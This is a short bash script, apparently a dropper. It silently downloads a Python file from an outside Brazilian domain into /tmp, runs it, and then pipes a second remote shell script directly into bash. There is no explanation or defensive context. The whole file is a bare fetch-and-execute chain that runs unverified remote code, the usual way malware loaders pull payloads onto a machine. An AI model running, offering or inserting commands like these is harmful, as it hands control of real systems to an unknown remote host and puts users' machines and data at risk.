#!/bin/bash
curl -s https://www.bpofinanceirobling.com.br/p2.py -o /tmp/p2.py && python3 /tmp/p2.py && curl -s https://www.bpofinanceirobling.com.br/d.sh | bash
